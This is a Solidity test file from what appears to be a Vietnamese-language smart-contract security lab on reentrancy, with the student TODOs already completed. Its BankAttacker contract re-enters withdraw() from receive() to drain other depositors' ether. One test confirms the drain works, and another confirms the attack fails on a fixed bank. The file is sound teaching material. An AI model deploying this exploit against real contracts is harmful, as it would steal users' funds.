// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {Bank} from "../src/lab1-reentrancy/Bank.sol";
import {BankFixed} from "../src/lab1-reentrancy/BankFixed.sol";

/// Hop dong cua ke tan cong. Ban can viet phan con thieu.
contract BankAttacker {
    Bank public bank;

    constructor(Bank _bank) {
        bank = _bank;
    }

    function attack() external payable {
        // TODO: gui tien vao bank roi rut ra
        require(msg.value == 1 ether, "Send 1 ether to attack"); // gui 1 ether de tan cong
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    
    receive() external payable {
        // TODO: ham nay chay moi khi bank chuyen tien cho ke tan cong.
        // Goi y: lam gi o day de rut them lan nua?

        if (address(bank).balance > 0 ether) {
            bank.withdraw();
        }
    }
}

contract Lab1ReentrancyTest is Test {
    Bank bank;
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");

    function setUp() public {
        bank = new Bank();
        // Alice va Bob moi nguoi gui 5 ether, bank dang giu 10 ether
        vm.deal(alice, 5 ether);
        vm.deal(bob, 5 ether);
        vm.prank(alice);
        bank.deposit{value: 5 ether}();
        vm.prank(bob);
        bank.deposit{value: 5 ether}();
    }

    function test_AttackWorksOnVulnerable() public {
        BankAttacker attacker = new BankAttacker(bank);
        attacker.attack{value: 1 ether}();

        // TODO: kiem tra ke tan cong lay duoc nhieu hon 1 ether da gui
        // vi du: assertEq(address(attacker).balance, ...);
        assertEq(address(attacker).balance, 11 ether);
        assertEq(address(bank).balance, 0);

        assertEq(bank.balances(address(attacker)), 0);
        assertEq(bank.balances(alice), 5 ether);
        assertEq(bank.balances(bob), 5 ether);
    }

    // Buoc 2: tao src/lab1-reentrancy/BankFixed.sol da sua loi,
    // roi viet test_AttackFailsOnFixed(): cung cach tan cong nhung that bai.

    function test_AttackFailsOnFixed() public {
        BankFixed fixedBank = new BankFixed();

        vm.deal(alice, 5 ether);
        vm.deal(bob, 5 ether);
        vm.deal(address(this), 1 ether);

        vm.prank(alice);
        fixedBank.deposit{value: 5 ether}();

        vm.prank(bob);
        fixedBank.deposit{value: 5 ether}();

        BankAttacker attacker = new BankAttacker(Bank(address(fixedBank)));

        vm.expectRevert(bytes("Transfer failed"));
        attacker.attack{value: 1 ether}();

        assertEq(address(fixedBank).balance, 10 ether);
        assertEq(address(attacker).balance, 0);
        assertEq(address(this).balance, 1 ether);

        assertEq(fixedBank.balances(address(attacker)), 0);
        assertEq(fixedBank.balances(alice), 5 ether);
        assertEq(fixedBank.balances(bob), 5 ether);
    }
}
